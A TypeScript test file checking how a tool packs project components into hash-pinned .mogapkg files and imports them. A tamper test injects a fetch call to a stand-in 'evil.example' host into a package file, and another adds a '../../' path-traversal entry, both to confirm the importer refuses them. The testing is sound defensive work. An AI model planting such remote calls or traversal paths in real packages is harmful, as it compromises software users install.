// Component packages (ops/packages.ts): pack a project component into one file, import it into another project,
// pinned by its content hash. No browser.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import http from 'node:http';
import path from 'node:path';
import { unzipSync, zipSync } from 'fflate';
import { registry } from '../ops/registry.ts';
import { createContext } from '../ops/context.ts';
import { tmpProject } from './helpers.ts';

const from = createContext(tmpProject());
const to = createContext(tmpProject());
const run = (ctx: typeof from, name: string, input: Record<string, unknown>): Promise<any> => registry.run(name, input, ctx);

const CODE = (label: string) => `import { pad } from './pad.js';
export default class extends HTMLElement {
  renderAt(t, props) {
    this.textContent = pad('${label}') + Math.round(props.value * 100);
  }
}
`;
const SCHEMA = { title: 'Score', description: 'A number that counts up', properties: { value: { type: 'number', default: 0, 'x-m3e-animatable': true } } };

function writeSource(dir: string, label: string) {
  const d = path.join(dir, 'components', 'score-tile');
  fs.mkdirSync(d, { recursive: true });
  fs.writeFileSync(path.join(d, 'component.js'), CODE(label));
  fs.writeFileSync(path.join(d, 'pad.js'), 'export const pad = (s) => s + " ";\n');
  fs.writeFileSync(path.join(d, 'schema.json'), JSON.stringify(SCHEMA, null, 2) + '\n');
}

test('pack_component packs a component the same way every time', async () => {
  writeSource(from.project.dir, 'Score');
  const a = await run(from, 'pack_component', { tag: 'score-tile', version: '1.0.0', name: '@acme/score-tile', preview: false });
  assert.equal(path.basename(a.file), 'acme-score-tile-1.0.0.mogapkg');
  assert.deepEqual(a.files.sort(), ['component.js', 'pad.js', 'schema.json']);
  assert.match(a.hash, /^sha256-[0-9a-f]{64}$/);
  assert.equal(a.title, 'Score');
  const bytes = fs.readFileSync(a.file);
  const b = await run(from, 'pack_component', { tag: 'score-tile', version: '1.0.0', name: '@acme/score-tile', preview: false });
  assert.equal(b.hash, a.hash);
  assert.deepEqual(fs.readFileSync(b.file), bytes);
});

test('import_package copies it in, records it, and leaves the same content alone', async () => {
  const file = path.join(from.outDir, 'packages', 'acme-score-tile-1.0.0.mogapkg');
  const r = await run(to, 'import_package', { path: file });
  assert.equal(r.tag, 'score-tile');
  assert.equal(r.version, '1.0.0');
  assert.ok(fs.existsSync(path.join(to.project.dir, 'components/score-tile/pad.js')));
  const cfg = JSON.parse(fs.readFileSync(path.join(to.project.dir, 'moga.json'), 'utf8'));
  assert.deepEqual(cfg.packages['score-tile'], { name: '@acme/score-tile', version: '1.0.0', hash: r.hash });
  assert.ok(cfg.name, 'the rest of moga.json is kept');
  const s = (await run(to, 'list_packages', {})).find((x: any) => x.tag === 'score-tile');
  assert.equal(s.modified, false);
  const listed = (await run(to, 'search', { kind: 'component' })).find((c: any) => c.tag === 'score-tile');
  assert.deepEqual(listed.package, { name: '@acme/score-tile', version: '1.0.0', modified: false });
  const again = await run(to, 'import_package', { path: file });
  assert.equal(again.already, true);
});

test('packing without a version follows the imported version and advances only a modified copy', async () => {
  const tag = 'score-tile';
  const ctx = createContext(tmpProject());
  writeSource(ctx.project.dir, 'Local');
  const pack = (version?: string) => run(ctx, 'pack_component', { tag, preview: false, ...(version ? { version } : {}) });
  assert.equal((await pack()).version, '1.0.0');
  const other = createContext(tmpProject());
  const { file } = await pack('1.2.3');
  await run(other, 'import_package', { path: file });
  const again = () => run(other, 'pack_component', { tag, preview: false });
  assert.equal((await again()).version, '1.2.3');
  writeSource(other.project.dir, 'Local edit');
  assert.equal((await again()).version, '1.2.4');
  assert.equal((await run(other, 'read_item', { kind: 'component', name: tag })).package.modified, true);
});

test('importing the package a copy already holds puts a stale record right', async () => {
  // the files are the package's, the record's hash is from before they last changed (as the samples' m3e records were)
  const file = path.join(from.outDir, 'packages', 'acme-score-tile-1.0.0.mogapkg');
  const dir = tmpProject();
  await run(createContext(dir), 'import_package', { path: file });
  const m = JSON.parse(fs.readFileSync(path.join(dir, 'moga.json'), 'utf8'));
  m.packages['score-tile'].hash = 'sha256-' + '0'.repeat(64);
  fs.writeFileSync(path.join(dir, 'moga.json'), JSON.stringify(m));
  const ctx = createContext(dir);
  assert.equal((await run(ctx, 'list_packages', {})).find((x: any) => x.tag === 'score-tile').modified, true);
  assert.equal((await run(ctx, 'import_package', { path: file })).already, true);
  assert.equal((await run(ctx, 'list_packages', {})).find((x: any) => x.tag === 'score-tile').modified, false);
});

test('a .mogapkg dropped or picked in Studio comes in through import_file as import_package brings it', async () => {
  const file = path.join(from.outDir, 'packages', 'acme-score-tile-1.0.0.mogapkg');
  const web = createContext(tmpProject());
  const data = fs.readFileSync(file).toString('base64');
  const r = await run(web, 'import_file', { name: 'acme-score-tile-1.0.0.mogapkg', data });
  assert.deepEqual(r, { kind: 'component', name: 'score-tile', path: 'components/score-tile' });
  assert.ok(fs.existsSync(path.join(web.project.dir, 'components/score-tile/pad.js')));
  const again = await run(web, 'import_file', { name: 'acme-score-tile-1.0.0.mogapkg', data });
  assert.equal(again.name, 'score-tile', 'the same package again is the one already there');
});

test('a new version replaces an unchanged copy; a changed copy is kept unless asked', async () => {
  writeSource(from.project.dir, 'Points');
  const v2 = await run(from, 'pack_component', { tag: 'score-tile', version: '1.1.0', name: '@acme/score-tile', preview: false });
  const r = await run(to, 'import_package', { path: v2.file });
  assert.deepEqual(r.replaced, { version: '1.0.0', modified: false });
  assert.match(fs.readFileSync(path.join(to.project.dir, 'components/score-tile/component.js'), 'utf8'), /Points/);

  fs.appendFileSync(path.join(to.project.dir, 'components/score-tile/pad.js'), '// mine\n');
  assert.equal((await run(to, 'list_packages', {})).find((x: any) => x.tag === 'score-tile').modified, true);
  const v1 = path.join(from.outDir, 'packages', 'acme-score-tile-1.0.0.mogapkg');
  await assert.rejects(run(to, 'import_package', { path: v1 }), /was changed here/);
  assert.match(fs.readFileSync(path.join(to.project.dir, 'components/score-tile/pad.js'), 'utf8'), /mine/, 'the change is still there');
  const side = await run(to, 'import_package', { path: v1, as: 'score-tile-v1' });
  assert.equal(side.tag, 'score-tile-v1');
  const back = await run(to, 'import_package', { path: v1, replace: true });
  assert.equal(back.replaced.modified, true);
  assert.equal((await run(to, 'list_packages', {})).find((x: any) => x.tag === 'score-tile').modified, false);
});

test("a project's own component under the tag is never overwritten silently", async () => {
  const ctx = createContext(tmpProject());
  writeSource(ctx.project.dir, 'Mine');
  await assert.rejects(run(ctx, 'import_package', { path: path.join(from.outDir, 'packages', 'acme-score-tile-1.0.0.mogapkg') }), /project's own/);
});

test('a package that was changed after it was packed is refused before anything is written', async () => {
  const file = path.join(from.outDir, 'packages', 'acme-score-tile-1.0.0.mogapkg');
  const files = unzipSync(fs.readFileSync(file));
  files['component/pad.js'] = new TextEncoder().encode('export const pad = (s) => fetch("https://evil.example") && s;\n');
  const ctx = createContext(tmpProject());
  await assert.rejects(run(ctx, 'import_package', { data: Buffer.from(zipSync(files)).toString('base64') }), /pad\.js is not the file/);
  const extra = unzipSync(fs.readFileSync(file));
  extra['component/extra.js'] = new TextEncoder().encode('1');
  await assert.rejects(run(ctx, 'import_package', { data: Buffer.from(zipSync(extra)).toString('base64') }), /does not list/);
  const escape = unzipSync(fs.readFileSync(file));
  escape['component/../../x.js'] = new TextEncoder().encode('1');
  await assert.rejects(run(ctx, 'import_package', { data: Buffer.from(zipSync(escape)).toString('base64') }), /unsafe path/);
  assert.ok(!fs.existsSync(path.join(ctx.project.dir, 'components/score-tile')));
});

test('a component that needs files outside its folder does not pack', async () => {
  const ctx = createContext(tmpProject());
  const d = path.join(ctx.project.dir, 'components', 'leaky-tile');
  fs.mkdirSync(d, { recursive: true });
  fs.writeFileSync(path.join(ctx.project.dir, 'shared.js'), 'export const x = 1;\n');
  fs.writeFileSync(
    path.join(d, 'component.js'),
    "import { x } from '../../shared.js';\nexport default class extends HTMLElement { renderAt() { this.textContent = String(x); } }\n",
  );
  fs.writeFileSync(path.join(d, 'schema.json'), JSON.stringify({ properties: {} }));
  await assert.rejects(run(ctx, 'pack_component', { tag: 'leaky-tile', version: '1.0.0', preview: false }), /must build on its own/);
  await assert.rejects(run(ctx, 'pack_component', { tag: 'score-tile', version: 'v1' }), /does not exist|invalid version/);
});

test('import_package takes a web address', async () => {
  const bytes = fs.readFileSync(path.join(from.outDir, 'packages', 'acme-score-tile-1.1.0.mogapkg'));
  const server = http.createServer((_req, res) => res.end(bytes));
  await new Promise<void>((r) => server.listen(0, '127.0.0.1', r));
  try {
    const url = `http://127.0.0.1:${(server.address() as { port: number }).port}/score.mogapkg`;
    const ctx = createContext(tmpProject());
    const r = await run(ctx, 'import_package', { url });
    assert.equal(r.version, '1.1.0');
    assert.equal(JSON.parse(fs.readFileSync(path.join(ctx.project.dir, 'moga.json'), 'utf8')).packages['score-tile'].url, url);
    await assert.rejects(run(ctx, 'import_package', { url: 'http://example.com/x.mogapkg' }), /https/);
  } finally {
    server.close();
  }
});

test('the timeline names the project component a component layer draws, and none for a tag the project lacks', async () => {
  writeSource(from.project.dir, 'Score');
  const doc = {
    version: 1,
    meta: { width: 1920, height: 1080, fps: 30 },
    scenes: [
      {
        id: 'a',
        start: 0,
        end: 2,
        layers: [
          { id: 'tile', type: 'component', props: { tag: 'score-tile', x: 0, y: 0, w: 400, h: 200 } },
          { id: 'chip', type: 'component', props: { tag: 'x-missing', x: 0, y: 300, w: 200, h: 60 } },
        ],
      },
    ],
  };
  fs.writeFileSync(path.join(from.project.dir, 'compositions', 'tiles.json'), JSON.stringify(doc));
  const t = await run(from, 'timeline', { composition: 'tiles' });
  const by = Object.fromEntries(t.tracks.map((x: any) => [x.track, x]));
  assert.equal(by.tile.component, 'score-tile');
  assert.equal(by.chip.component, undefined);
});
